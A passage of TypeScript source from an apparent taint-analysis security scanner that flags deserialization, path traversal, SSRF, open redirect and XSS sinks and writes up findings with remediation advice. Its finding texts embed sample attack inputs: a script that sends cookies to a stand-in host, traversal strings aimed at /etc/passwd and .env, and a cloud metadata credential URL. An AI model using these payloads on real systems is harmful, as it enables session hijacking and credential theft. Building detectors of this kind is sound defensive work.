                    'Replace dynamic code execution with `JSON.parse()`, static allowlist maps, or a safe non-JS parser.',
                  verificationMethod: 'Remove dynamic evaluation sinks and validate all external expressions against a strict allowlist.',
                  references: [{ standard: 'CWE', id: 'CWE-95', label: 'Eval Injection' }],
                  affectedComponents: ['Dynamic Code Evaluator'],
                });
                break;
              }
            }
          }
        }

        // ── SINK 5: Unsafe Deserialization (unserialize / yaml.load / yaml.unsafeLoad)
        if (beCtx && node.type === 'CallExpression' && args.length >= 1) {
          const fullCallee = nodeText(sCode, callee);
          const isNodeSerialize = mName === 'unserialize' || calleeName === 'unserialize';
          const isYamlUnsafe =
            (mName === 'unsafeLoad' || calleeName === 'unsafeLoad') && /\byaml\b/i.test(fullCallee + ' ' + sCode);
          const isYamlLoad =
            (mName === 'load' || calleeName === 'load') &&
            /\b(?:js-yaml|yaml)\b/i.test(objName + ' ' + sCode) &&
            (/(?:^|\.)(?:yaml|jsyaml|jsYaml)\.load$/.test(fullCallee) ||
              (fullCallee === 'load' && NAMED_YAML_LOAD.test(sCode)));
          const isSafeYamlSchema =
            args.length >= 2 && /\b(?:JSON_SCHEMA|FAILSAFE_SCHEMA|CORE_SCHEMA)\b/.test(nodeText(sCode, args[1]));

          if (isNodeSerialize || isYamlUnsafe || (isYamlLoad && !isSafeYamlSchema)) {
            const evalRes = evaluateExpr(args[0], curEnv);
            const tainted = isUnsanitizedFor(evalRes.value, 'code') ? evalRes.value : null;
            if (evalRes.value && !tainted) provenSafeSinks.add(`${sFile.path}:${line}`);
            if (tainted) {
              const api = mName || calleeName;
              emitOnce({
                ruleId: 'TAINT-UNSAFE-DESERIALIZATION',
                vulnFamily: 'unsafe-deserialization',
                sinkKey: `deser:${api}:line:${line}`,
                title: `Untrusted Input Flows into Unsafe Deserialization (\`${api}()\`)`,
                description: `Untrusted input (${tainted.sourceLabel}) flows into \`${api}()\`, risking remote code execution during deserialization.`,
                vulnerabilityCategory: 'Unsafe Deserialization',
                cweId: 'CWE-502',
                owaspCategory: 'A08:2021 Software and Data Integrity Failures',
                severity: isNodeSerialize || isYamlUnsafe ? 'Critical' : 'High',
                confidence: 'High',
                verificationStatus: 'Strong Evidence',
                verificationRationale: `Bounded inter-procedural taint trace confirmed untrusted input from \`${tainted.sourceLabel}\` reaching \`${api}()\`.`,
                engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
                file: sFile.path,
                line,
                column: col,
                evidence: buildCodeEvidence(sFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
                taintPath: makeFinalSteps(tainted, `Unsafe deserialization sink (${api})`, sFile, line, fullSnippet),
                perspectives: getRulePerspectives('TAINT-UNSAFE-DESERIALIZATION'),
                userFriendlyExplanation:
                  'Untrusted data from a user request is deserialized by an unsafe parser that can run embedded JavaScript functions.',
                technicalExplanation:
                  `Deserializing tainted input via \`${api}()\` permits code execution gadgets or unsafe object instantiation.`,
                attackScenario: 'An attacker sends a crafted payload containing executable serialized function tags.',
                potentialImpact: 'Remote Code Execution (RCE) and server compromise.',
                recommendedRemediation: 'Use `JSON.parse()` with schema validation, or `yaml.load(data, { schema: yaml.JSON_SCHEMA })`.',
                verificationMethod: 'Confirm unsafe deserializers are replaced with JSON.parse or safe YAML schemas.',
                references: [{ standard: 'CWE', id: 'CWE-502', label: 'Deserialization of Untrusted Data' }],
                affectedComponents: ['Serialization Layer'],
              });
            }
          }
        }

        // ── SINK 6: Path Traversal (Task G — Variable-Specific Confinement!) ──
        // Express confines sendFile/download to a fixed `root` option and rejects traversal.
        const hasFixedRoot =
          isResponseReceiver &&
          args.slice(1).some(
            (a) =>
              a.type === 'ObjectExpression' &&
              ((a.properties as AstNode[] | undefined) || []).some(
                (p) =>
                  p.type === 'ObjectProperty' &&
                  (p.key as AstNode | undefined)?.name === 'root' &&
                  !evaluateExpr(p.value as AstNode, curEnv).value,
              ),
          );
        if (
          beCtx &&
          node.type === 'CallExpression' &&
          (mName ? FS_SINKS.has(mName) || (mName === 'download' && isResponseReceiver) : fsImports(sinkMod).has(calleeName)) &&
          !(hasFixedRoot && (mName === 'sendFile' || mName === 'download')) &&
          args.length >= 1 &&
          // `handle.writeFile(bytes)`: an open file, so its one argument is the content.
          !(isMember && args.length < 2 && /^(?:writeFile|appendFile)$/.test(mName ?? ''))
        ) {
          const pathArg = args[0];
          const fsName = mName ?? calleeName;
          const evalRes = evaluateExpr(pathArg, curEnv);
          const tv = evalRes.value;
          if (tv && !tv.pathState.hasSeparatorBoundaryCheck) {
            const weakPrefixNote = tv.pathState.hasWeakPrefixCheckOnly
              ? ' A prefix check (`.startsWith(baseDir)`) was found on this path, but it lacks a trailing directory separator (`+ path.sep`), allowing sibling-directory bypass (e.g., `/app/uploads_secret` matching `/app/uploads`).'
              : '';
            const basenameNote = tv.pathState.usedBasenameOnly
              ? ' `path.basename()` strips directory separators, but without canonical `path.resolve()` + separator boundary check and symlink resolution (`fs.realpathSync`), symlink or base-directory assumptions remain unverified.'
              : '';

            emitOnce({
              ruleId: 'TAINT-PATH-TRAVERSAL',
              vulnFamily: 'path-traversal',
              sinkKey: `path:${fsName}:line:${line}`,
              title: tv.pathState.hasWeakPrefixCheckOnly
                ? `Path Traversal (Incomplete Prefix Check Without Separator) in \`${fsName}()\``
                : tv.pathState.usedBasenameOnly
                  ? `Unverified Filesystem Containment (\`path.basename\` Only) in \`${fsName}()\``
                  : `Path Traversal: Untrusted Input Flows into Filesystem \`${fsName}()\``,
              description: `Untrusted input (${tv.sourceLabel}) flows into filesystem operation \`${fsName}()\` without verified separator-terminated directory containment on this path variable.${weakPrefixNote}${basenameNote}`,
              vulnerabilityCategory: 'Path Traversal & Arbitrary File Access',
              cweId: 'CWE-22',
              owaspCategory: 'A01:2021 Broken Access Control',
              severity: tv.pathState.usedBasenameOnly ? 'Medium' : 'High',
              confidence: tv.pathState.usedBasenameOnly ? 'Medium' : 'High',
              verificationStatus: tv.pathState.usedBasenameOnly ? 'Needs Review' : 'Strong Evidence',
              verificationRationale: tv.pathState.hasWeakPrefixCheckOnly
                ? `Taint trace reached \`${fsName}()\` with only a non-separator prefix check on this specific variable — vulnerable to sibling-directory prefix bypass.`
                : tv.pathState.usedBasenameOnly
                  ? `Taint trace reached \`${fsName}()\` through \`path.basename()\` without canonical directory boundary or symlink (\`realpathSync\`) verification.`
                  : `Bounded inter-procedural taint trace confirmed flow from \`${tv.sourceLabel}\` (${tv.sourceFile}:${tv.sourceLine}) into \`${fsName}()\` without verified directory containment on this specific path variable.`,
              engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
              file: sFile.path,
              line,
              column: col,
              evidence: buildCodeEvidence(sFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
              taintPath: makeFinalSteps(tv, `Filesystem sink (${fsName})`, sFile, line, fullSnippet),
              perspectives: getRulePerspectives('TAINT-PATH-TRAVERSAL'),
              userFriendlyExplanation:
                'User input chooses which file the server reads or writes without properly proving the final resolved path stays inside the intended folder (including a trailing path separator). Attackers can use `../` or sibling-folder prefixes to read sensitive files like `.env`.',
              technicalExplanation:
                `Path variable reaching \`${fsName}()\` lacked canonical \`path.resolve()\` + separator-terminated containment (\`resolved.startsWith(baseDir + path.sep)\`).${weakPrefixNote}${basenameNote}`,
              attackScenario: tv.pathState.hasWeakPrefixCheckOnly
                ? 'If the upload folder is `/srv/uploads`, an attacker requests `../uploads-private/secrets.json` which passes `.startsWith("/srv/uploads")` without a trailing separator.'
                : 'An attacker sends `?file=../../../../etc/passwd` or `?file=../../.env` to read private secrets from the server filesystem.',
              potentialImpact: 'Arbitrary server file disclosure, credential theft, or overwriting application code.',
              recommendedRemediation:
                'Canonicalize with `const resolved = path.resolve(BASE_DIR, userInput);` and verify `resolved.startsWith(path.resolve(BASE_DIR) + path.sep)`. If symlinks may exist inside `BASE_DIR`, also verify with `fs.realpathSync()`.',
              remediationExample: {
                beforeLabel: 'Safe canonical path confinement',
                afterCode:
                  'const base = path.resolve(UPLOAD_DIR);\nconst target = path.resolve(base, String(req.query.file || ""));\nif (!target.startsWith(base + path.sep)) return res.status(403).end();\nreturn res.sendFile(target);',
              },
              verificationMethod:
                'Test with `../../.env` and sibling prefix `../uploads_other/file` and verify HTTP 403 is returned.',
              references: [
                { standard: 'CWE', id: 'CWE-22', label: 'Improper Limitation of a Pathname to a Restricted Directory' },
                { standard: 'OWASP', id: 'A01:2021', label: 'Broken Access Control' },
              ],
              affectedComponents: ['Filesystem Access Handler'],
            });
          }
        }

        // Unpacking an uploaded archive: entry names inside it may climb out of the target directory.
        if (beCtx && mName === 'extractAllTo' && /['"]adm-zip['"]/.test(sCode)) {
          const archive = (callee as AstNode).object as AstNode;
          const tv = evaluateExpr(archive, curEnv).value;
          if (tv) emitFinding('TAINT-PATH-TRAVERSAL', 'path-traversal', 'CWE-22', 'High', 'Zip Slip: Uploaded Archive Extracted Without Checking Entry Names', 'Resolve every entry path and reject those outside the target directory.', tv, sFile, line, col, fullSnippet);
        }

        // express-fileupload: `upload.mv(dir + upload.name)` stores whatever name and type the client chose.
        if (beCtx && mName === 'mv' && args.length >= 1 && !/\b(\w+)\s*=\s*(?:new Set\(\s*)?\[\s*['"`][\s\S]*\b\1\.(?:includes|has)\(/.test(sCode)) {
          const tv = evaluateExpr(args[0], curEnv).value;
          if (tv && /^req\.files\b/.test(tv.sourceLabel) && !tv.pathState.usedBasenameOnly) emitFinding('BE-UNRESTRICTED-UPLOAD', 'unrestricted-file-upload', 'CWE-434', 'High', 'Uploaded File Stored Under the Name the Client Chose', 'Generate the file name on the server and accept only an allow-listed set of types.', tv, sFile, line, col, fullSnippet);
        }

        // ── SINK 7: SSRF ──────────────────────────────────────────────────────
        if (beCtx && node.type === 'CallExpression' && args.length >= 1) {
          const clientAlias = isMember && /^\w+$/.test(objName) && new RegExp(
            `\\b${objName}\\s*=\\s*(?:require\\(\\s*['"](?:axios|got|needle|superagent|request|request-promise|https?)['"]|[^;\\n?]+\\?\\s*https?\\s*:\\s*https?\\b)|import\\s+${objName}\\s+from\\s+['"](?:axios|got|needle|superagent|request|node-fetch)['"]|\\b${objName}\\s*=\\s*(?:require\\(\\s*['"]axios['"]\\s*\\)|axios)\\.create\\(|\\{[^}]*\\b${objName}\\b[^}]*\\}\\s*(?:=\\s*require\\(|from)\\s*['"]node-libcurl['"]`).test(sCode);
          const isHttpClient =
            calleeName === 'fetch' || (mName === 'fetch' && /^(?:global|globalThis|window|undici)$/.test(objName)) ||
            calleeName === 'axios' ||
            calleeName === 'got' ||
            calleeName === 'request' ||
            calleeName === 'ky' ||
            (callee?.type === 'MemberExpression' &&
              // A headless browser on the server opens whatever address it is told to, `file:` included.
              mName === 'goto' && /^(?:\w*[pP]age|tab|frame)$/.test(objName) && /puppeteer|playwright|newPage\(/.test(sCode)) ||
            (callee?.type === 'MemberExpression' &&
              ['get', 'post', 'put', 'patch', 'delete', 'head', 'request'].includes(mName || '') &&
              (clientAlias || /^(?:axios(?:\.default)?|http|https|got|undici|needle|superagent|request|ky)$/.test(objName)));

          if (isHttpClient) {
            let target = args[0];
            if (target.type === 'ObjectExpression') {
              const url = (target.properties as AstNode[]).find((p) => /^(?:url|baseURL|uri|host|hostname)$/.test(String((p.key as AstNode | undefined)?.name ?? '')));
              if (url) target = url.value as AstNode;
            }
            // `https://fixed.host/...` cannot be steered to another server by what follows.
            const fixedHost = /^[a-z]+:\/\/[^/?#]+[/?#]/i.test(literalHead(target, sCode));
            const evalRes = evaluateExpr(target, curEnv);
            const address = evalRes.value ?? ['url', 'uri', 'baseURL', 'host', 'hostname'].map((k) => evalRes.props?.get(k)).find(Boolean) ?? null;
            // `assertPublicUrl(target)` above the call refuses by throwing.
            const refused = target.type === 'Identifier' && new RegExp(`\\b(?:assert|ensure|require|validate|check|verify)\\w*(?:Public|Safe|External|Allowed|Remote)\\w*(?:Url|URL|Uri|Host|Address|Target)\\w*\\(\\s*${String(target.name).replace(/\$/g, '\\$')}\\s*[,)]`).test(sCode.slice(Math.max(0, Number(node.start) - 2000), Number(node.start)));
            const tainted = !fixedHost && !ownMethod && !refused && isUnsanitizedFor(address, 'ssrf') ? address : null;
            if (tainted) {
              const api = mName ? `${objName}.${mName}` : calleeName;
              emitOnce({
                ruleId: 'TAINT-SSRF',
                vulnFamily: 'ssrf',
                sinkKey: `ssrf:${api}:line:${line}`,
                title: `Server-Side Request Forgery (SSRF): Untrusted URL Flows into \`${api}()\``,
                description: `Untrusted input (${tainted.sourceLabel}) controls the outbound URL requested by server-side HTTP client \`${api}()\`.`,
                vulnerabilityCategory: 'Server-Side Request Forgery (SSRF)',
                cweId: 'CWE-918',
                owaspCategory: 'A10:2021 Server-Side Request Forgery',
                severity: 'High',
                confidence: 'High',
                verificationStatus: 'Strong Evidence',
                verificationRationale: `Bounded inter-procedural taint trace confirmed flow from \`${tainted.sourceLabel}\` (${tainted.sourceFile}:${tainted.sourceLine}) into outbound HTTP client \`${api}()\` without host allowlisting.`,
                engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
                file: sFile.path,
                line,
                column: col,
                evidence: buildCodeEvidence(sFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
                taintPath: makeFinalSteps(tainted, `Outbound HTTP client sink (${api})`, sFile, line, fullSnippet),
                perspectives: getRulePerspectives('TAINT-SSRF'),
                userFriendlyExplanation:
                  'Your server fetches a web address supplied by the user. Attackers can point it at internal services or cloud metadata endpoints (`169.254.169.254`) to steal private infrastructure credentials.',
                technicalExplanation:
                  'Unvalidated outbound HTTP requests allow attackers to pivot into internal RFC1918 networks, loopback services, and cloud instance metadata endpoints.',
                attackScenario:
                  'An attacker supplies `http://169.254.169.254/latest/meta-data/iam/security-credentials/` and reads temporary cloud IAM credentials from the response.',
                potentialImpact: 'Internal network scanning, cloud IAM credential theft, and access to private internal APIs.',
                recommendedRemediation:
                  'Parse the URL with `new URL()`, restrict protocol to `https:`, enforce a strict domain allowlist, and block private/loopback/link-local IP ranges after DNS resolution.',
                verificationMethod: 'Submit `http://127.0.0.1` and `http://169.254.169.254` and confirm the server rejects them.',
                references: [
                  { standard: 'CWE', id: 'CWE-918', label: 'Server-Side Request Forgery (SSRF)' },
                  { standard: 'OWASP', id: 'A10:2021', label: 'Server-Side Request Forgery' },
                ],
                affectedComponents: ['Outbound HTTP Client'],
              });
            }
          }
        }

        // ── SINK 7b: Backend Express Open Redirect (`res.redirect(tainted)`) ──
        const locationHeader = isMember ? locationHeaderValue(mName, args) : undefined;
        if (
          beCtx &&
          isCall &&
          ((locationHeader !== undefined && /^(?:res|response|reply)$/i.test(objName)) ||
            (isMember && /^(?:redirect|location)$/.test(mName ?? '') && /^(?:res|response|reply|ctx|NextResponse)$/i.test(objName)) ||
            (/^(?:redirect|permanentRedirect)$/.test(calleeName) && /['"]next\/navigation['"]/.test(sCode))) &&
          args.length >= 1
        ) {
          const urlArg = locationHeader ?? (args.length >= 2 && args[0].type === 'NumericLiteral' ? args[1] : args[0]);
          const evalRes = evaluateExpr(urlArg, curEnv);
          // A literal `/segment...` prefix pins the destination to this origin.
          const prefix = literalHead(urlArg);
          // `${origin}/login` with the origin of the request's own address stays here as well.
          const ownOrigin = /^`\$\{(?:origin|[\w.]+\.nextUrl\.origin)\}\/[^/\\]/.test(nodeText(sCode, urlArg)) &&
            (/\.nextUrl\.origin\}/.test(nodeText(sCode, urlArg)) || (/\borigin\b[^}\n]*\}?\s*=\s*(?:new URL\(\s*\w+\.url\s*\)|\w+\.nextUrl\b)/.test(sCode) &&
              !/\borigin\b[^}\n]*\}?\s*=(?!=|\s*(?:new URL\(\s*\w+\.url\s*\)|\w+\.nextUrl\b))/.test(sCode)));
          const tainted =
            !/^\/[^/\\]/.test(prefix) && !ownOrigin && isUnsanitizedFor(evalRes.value, 'redirect') &&
            // A link cannot set the visitor's cookies.
            !/^req\.cookies/.test(evalRes.value.sourceLabel) ? evalRes.value : null;
          if (tainted) {
            emitOnce({
              ruleId: 'TAINT-OPEN-REDIRECT',
              vulnFamily: 'open-redirect',
              sinkKey: `redirect:res.redirect:line:${line}`,
              title: 'Server-Side Open Redirect via `res.redirect()`',
              description: `Untrusted request input (${tainted.sourceLabel}) controls the redirect destination passed to \`${objName}.redirect()\` without strict relative-path or origin validation.`,
              vulnerabilityCategory: 'Open Redirect',
              cweId: 'CWE-601',
              owaspCategory: 'A01:2021 Broken Access Control',
              severity: 'Medium',
              confidence: 'High',
              verificationStatus: 'Strong Evidence',
              verificationRationale: `Bounded inter-procedural taint trace confirmed flow from \`${tainted.sourceLabel}\` (${tainted.sourceFile}:${tainted.sourceLine}) into \`${objName}.redirect()\` without strict allowlist or single-slash relative-path validation.`,
              engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
              file: sFile.path,
              line,
              column: col,
              evidence: buildCodeEvidence(sFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
              taintPath: makeFinalSteps(tainted, `HTTP redirect sink (${objName}.redirect)`, sFile, line, fullSnippet),
              perspectives: getRulePerspectives('TAINT-OPEN-REDIRECT'),
              userFriendlyExplanation:
                'Your server redirects users to a URL supplied in the request without verifying it belongs to your domain. Attackers can abuse your trusted link to send victims to phishing pages.',
              technicalExplanation:
                'Unvalidated `res.redirect()` targets accept arbitrary external URLs (`https://evil.example`) or protocol-relative URLs (`//evil.example`).',
              attackScenario:
                'An attacker distributes `https://yourapp.example/redirect?url=https://evil-login.example` to harvest user credentials.',
              potentialImpact: 'Phishing, credential harvesting, and OAuth token redirection.',
              recommendedRemediation:
                'Validate redirect targets against a strict allowlist of trusted origins/paths or allow only relative paths matching `/^\\/(?!\\/)[^\\s]*$/`.',
              verificationMethod:
                'Request the route with `?url=https://example.org` and `?url=//example.org` and verify HTTP 400 is returned.',
              references: [{ standard: 'CWE', id: 'CWE-601', label: 'URL Redirection to Untrusted Site' }],
              affectedComponents: ['Express Redirect Handler'],
            });
          }
        }

        // ── SINK 7c: Backend Reflected XSS (`res.send/write/end` with HTML markup + tainted input)
        if (
          beCtx &&
          isCall &&
          isMember &&
          (mName === 'send' || mName === 'write' || mName === 'end') &&
          isResponseReceiver &&
          args.length >= 1
        ) {
          const bodyArg = args[0];
          const bodyArgText = nodeText(sCode, bodyArg);
          const looksLikeHtmlResponse =
            /<[a-zA-Z][a-zA-Z0-9]*[\s>\/]/.test(bodyArgText) ||
            /text\/html/i.test(sCode) ||
            sendsImportedHtmlHeaders(sinkMod) ||
            // Express serves a string as HTML unless a content type was set.
            (mName === 'send' && (bodyArg.type === 'TemplateLiteral' || bodyArg.type === 'BinaryExpression') && /['"`]/.test(bodyArgText) &&
              !/\.(?:type|contentType)\(|text\/plain|['"]Content-Type['"]/i.test(sCode));
          const evalRes = evaluateExpr(bodyArg, curEnv);
          // A query or path value sent as the whole body is served as HTML.
          // shortcut: a response type is looked for in the 15 lines above, track the response object if handlers get longer.
          const echoed = mName === 'send' && /^(?:Optional)?(?:MemberExpression)$|^Identifier$/.test(bodyArg.type) && /^req\.(?:query|params|body)\.[\w$]+$/.test(evalRes.value?.sourceLabel ?? '')
            && !/\.(?:type|contentType)\(|text\/plain|['"]Content-Type['"]/i.test(sCode.split('\n').slice(Math.max(0, line - 15), line).join('\n'));
          // `${callback}(${json})`: whatever the caller names runs in the page that loads the script.
          const script = bodyArg.type === 'Identifier' ? new RegExp(`\\b${String(bodyArg.name)}\\s*=\\s*([^;]+)`).exec(sCode)?.[1] ?? '' : bodyArgText;
          const name = /(?:^|\$\{)\s*([A-Za-z_$][\w$.]*)/.exec(script.trim())?.[1];
          const checkedName = name && new RegExp(`\\.test\\(\\s*(?:String\\()?${name.replace(/[$.]/g, '\\$&')}\\b`).test(sCode);
          if (!checkedName && /^`\s*(?:\/\*\*\/\s*)?\$\{[^}]+\}\s*\(|^[\w.]+\s*\+\s*['"]\(/.test(script.trim()) && isUnsanitizedFor(evalRes.value, 'html') && !looksLikeHtmlResponse) {
            emitFinding('TAINT-REFLECTED-XSS', 'reflected-xss', 'CWE-79', 'High', 'JSONP Callback Name Taken From the Request', 'Accept only word characters in the callback name, use res.jsonp(), or answer with JSON and CORS.', evalRes.value, sFile, line, col, fullSnippet);
          }
          if (looksLikeHtmlResponse || echoed || evalRes.value?.inHtml) {
            const tainted = isUnsanitizedFor(evalRes.value, 'html') ? evalRes.value : null;
            if (tainted) {
              emitOnce({
                ruleId: 'TAINT-REFLECTED-XSS',
                vulnFamily: 'reflected-xss',
                sinkKey: `reflected-xss:${objName}.${mName}:line:${line}`,
                title: `Server-Side Reflected XSS via \`${objName}.${mName}()\``,
                description: `Untrusted request input (${tainted.sourceLabel}) is interpolated directly into an HTML HTTP response sent via \`${objName}.${mName}()\` without HTML encoding.`,
                vulnerabilityCategory: 'Cross-Site Scripting (XSS)',
                cweId: 'CWE-79',
                owaspCategory: 'A03:2021 Injection',
                severity: 'High',
                // Reflecting a body needs a cross-site form post, and a JSON body may not be a string.
                confidence: tainted.certainty === 'potential' || (echoed && /^req\.body/.test(tainted.sourceLabel) && !looksLikeHtmlResponse) ? 'Medium' : 'High',
                verificationStatus: 'Strong Evidence',
                verificationRationale: `Bounded inter-procedural taint trace confirmed untrusted input \`${tainted.sourceLabel}\` (${tainted.sourceFile}:${tainted.sourceLine}) interpolated directly into HTML response \`${objName}.${mName}()\` without HTML escaping.`,
                engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
                file: sFile.path,
                line,
                column: col,
                evidence: buildCodeEvidence(sFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
                additionalEvidence: htmlHoles(bodyArg, curEnv).filter((l) => l !== line).map((l) => buildCodeEvidence(sFile, l, 'Layer 3 — Bounded Inter-Procedural Taint Engine')),
                taintPath: makeFinalSteps(tainted, `HTTP HTML response sink (${objName}.${mName})`, sFile, line, fullSnippet),
                perspectives: getRulePerspectives('TAINT-REFLECTED-XSS'),
                userFriendlyExplanation:
                  'Your server inserts user input straight into an HTML page response without escaping `<` and `>`. Attackers can craft links that run malicious JavaScript inside visitors’ browsers.',
                technicalExplanation:
                  'Interpolating untrusted request parameters into raw HTML sent by Express `res.send()`/`res.write()` without entity encoding enables reflected XSS.',
                attackScenario:
                  'An attacker sends a victim a link containing `?q=<script>fetch("https://evil.example/?c="+document.cookie)</script>`.',
                potentialImpact: 'Client-side script execution, session hijacking, and unauthorized user actions.',
                recommendedRemediation:
                  'Escape HTML entities (`escapeHtml()` / `he.encode()`), return structured JSON via `res.json()`, or render through an auto-escaping template engine.',
                verificationMethod:
                  'Supply `<img src=x onerror=alert(1)>` in the parameter and confirm the HTML response encodes `<` and `>` as `&lt;` and `&gt;`.',
                references: [
                  { standard: 'CWE', id: 'CWE-79', label: 'Improper Neutralization of Input During Web Page Generation (XSS)' },
                  { standard: 'OWASP', id: 'A03:2021', label: 'Injection' },
                ],
                affectedComponents: ['Express HTTP Response Handler'],
              });
            }
          }
        }

        // ── SINK 8: Frontend DOM-Based XSS Calls (insertAdjacentHTML, document.write/writeln)
        if (feCtx && isCall && isMember) {
          let htmlArg: AstNode | undefined;
          let sinkLabel = '';
          if (mName === 'insertAdjacentHTML' && args.length >= 2) {
            htmlArg = args[1];
            sinkLabel = 'insertAdjacentHTML';
          } else if ((mName === 'write' || mName === 'writeln') && objName === 'document' && args.length >= 1) {
            htmlArg = args[0];
            sinkLabel = `document.${mName}`;
          }
          if (htmlArg) {
            const evalRes = evaluateExpr(htmlArg, curEnv);
            const tainted = isUnsanitizedFor(evalRes.value, 'html') ? evalRes.value : null;
            if (tainted) {
              emitOnce({
                ruleId: 'TAINT-DOM-XSS',
                vulnFamily: 'dom-xss',
                sinkKey: `dom-xss:${sinkLabel}:line:${line}`,
                title: `DOM-Based XSS: Untrusted Input Flows into \`${sinkLabel}()\``,
                description: `Untrusted client-side data (${tainted.sourceLabel}) flows into \`${sinkLabel}()\` without HTML sanitization.`,
                vulnerabilityCategory: 'DOM-Based Cross-Site Scripting (XSS)',
                cweId: 'CWE-79',
                owaspCategory: 'A03:2021 Injection',
                severity: 'High',
                confidence: 'High',
                verificationStatus: 'Strong Evidence',
                verificationRationale: `Bounded inter-procedural taint trace confirmed untrusted DOM/API source \`${tainted.sourceLabel}\` reaching \`${sinkLabel}()\` without \`DOMPurify.sanitize()\`.`,
                engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
                file: sFile.path,
                line,
                column: col,
                evidence: buildCodeEvidence(sFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
                taintPath: makeFinalSteps(tainted, `DOM HTML sink (${sinkLabel})`, sFile, line, fullSnippet),
                perspectives: getRulePerspectives('TAINT-DOM-XSS'),
                userFriendlyExplanation:
                  `Untrusted data from \`${tainted.sourceLabel}\` is injected directly into the page with \`${sinkLabel}()\`, allowing malicious HTML/JavaScript to execute in visitors’ browsers.`,
                technicalExplanation:
                  `Untrusted input reaches \`${sinkLabel}()\` without passing through an HTML sanitizer such as DOMPurify.`,
                attackScenario: 'An attacker shares a crafted URL or sends a postMessage containing `<img src=x onerror=alert(1)>`.',
                potentialImpact: 'Client-side script execution, token theft, and session hijacking.',
                recommendedRemediation: 'Use `textContent` for plain text, or sanitize rich HTML with `DOMPurify.sanitize()`.',
                verificationMethod: 'Verify `<img src=x onerror=alert(1)>` in the source is rendered inert.',
                references: [{ standard: 'CWE', id: 'CWE-79', label: 'Cross-site Scripting (XSS)' }],
                affectedComponents: ['Browser DOM Sink'],
              });
            }
          }

          // Frontend Open Redirect calls: location.assign(x) / location.replace(x)
          if ((mName === 'assign' || mName === 'replace') && /location$/.test(objName) && args.length >= 1) {
            const evalRes = evaluateExpr(args[0], curEnv);
            const tainted = isUnsanitizedFor(evalRes.value, 'redirect') ? evalRes.value : null;
            if (tainted) {
              emitOnce({
                ruleId: 'TAINT-OPEN-REDIRECT',
                vulnFamily: 'open-redirect',
                sinkKey: `redirect:location.${mName}:line:${line}`,
                title: `Client-Side Open Redirect via \`location.${mName}()\``,
                description: `Untrusted input (${tainted.sourceLabel}) controls browser navigation in \`location.${mName}()\` without relative-path validation.`,
                vulnerabilityCategory: 'Open Redirect',
                cweId: 'CWE-601',
                owaspCategory: 'A01:2021 Broken Access Control',
                severity: 'Medium',
                confidence: 'High',
                verificationStatus: 'Strong Evidence',
                verificationRationale: `Taint trace confirmed \`${tainted.sourceLabel}\` flowing into \`location.${mName}()\` without origin/relative-path validation.`,
                engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
                file: sFile.path,
                line,
                column: col,
                evidence: buildCodeEvidence(sFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
                taintPath: makeFinalSteps(tainted, `Browser navigation sink (location.${mName})`, sFile, line, fullSnippet),
                perspectives: getRulePerspectives('TAINT-OPEN-REDIRECT'),
                userFriendlyExplanation:
                  'Your frontend redirects the browser to a URL from untrusted input. Attackers can send users a link on your domain that immediately forwards them to a phishing site.',
                technicalExplanation:
                  'Unvalidated redirect targets accept external origins or `javascript:` URLs.',
                attackScenario: 'An attacker crafts `?next=https://evil-login.example` to steal credentials.',
                potentialImpact: 'Phishing and credential harvesting using your trusted domain.',
                recommendedRemediation: 'Allow only relative paths starting with `/` (and not `//`) or verify against an explicit origin allowlist.',
                verificationMethod: 'Test `?next=https://example.com` and verify redirection is blocked.',
                references: [{ standard: 'CWE', id: 'CWE-601', label: 'URL Redirection to Untrusted Site' }],
                affectedComponents: ['Client Navigation'],
              });
            }
          }
        }
      };

      const checkJsxSinksInNode = (stmt: AstNode, curEnv: TaintEnv) => {
        if (!isFrontendCtx) return;
        walkAst(stmt, (n) => {
          // A server-provided value used whole as a link can be a `javascript:` URL.
          if (n.type === 'JSXAttribute' && (n.name as AstNode | undefined)?.name === 'href') {
            const expr = (n.value as AstNode | undefined)?.expression as AstNode | undefined;
            if (expr && (expr.type === 'Identifier' || expr.type === 'MemberExpression')) {
              const tv = evaluateExpr(expr, curEnv).value;
              if (tv && tv.sourceLabel.startsWith('req.') && !tv.sanitizedFor.has('redirect')) {
                emitFinding('TAINT-DOM-XSS', 'dom-xss', 'CWE-79', 'High', 'Untrusted URL Used as a Link Target (`javascript:` URL XSS)', 'Allow only `http:`, `https:` or same-site relative URLs before rendering the link.', tv, curFile, nodeLine(n), nodeCol(n), nodeText(curCode, n));
              }
            }
          }
          if (n.type === 'JSXAttribute' && (n.name as AstNode | undefined)?.name === 'dangerouslySetInnerHTML') {
            const valNode = n.value as AstNode | undefined;
            let htmlExpr: AstNode | undefined;
            if (valNode?.type === 'JSXExpressionContainer') {
              const expr = valNode.expression as AstNode | undefined;
              if (expr?.type === 'ObjectExpression') {
                const props = (expr.properties as AstNode[] | undefined) || [];
                const htmlProp = props.find(
                  (p) =>
                    p.type === 'ObjectProperty' &&
                    ((p.key as AstNode | undefined)?.name === '__html' || getStringValue(p.key as AstNode) === '__html'),
                );
                htmlExpr = htmlProp?.value as AstNode | undefined;
              } else {
                htmlExpr = expr;
              }
            }
            if (htmlExpr) {
              const evalRes = evaluateExpr(htmlExpr, curEnv);
              const line = nodeLine(n);
              const col = nodeCol(n);
              const isProvenSafeHtml = Boolean(
                evalRes.provenHtmlSanitized || evalRes.value?.sanitizedFor.has('html'),
              );
              if (isProvenSafeHtml) {
                provenSanitizedDomSinks.add(`${curFile.path}:${line}`);
              }
              const tainted = isUnsanitizedFor(evalRes.value, 'html') ? evalRes.value : null;
              if (tainted) {
                emitOnce({
                  ruleId: 'TAINT-DOM-XSS',
                  vulnFamily: 'dom-xss',
                  sinkKey: `dom-xss:dangerouslySetInnerHTML:line:${line}`,
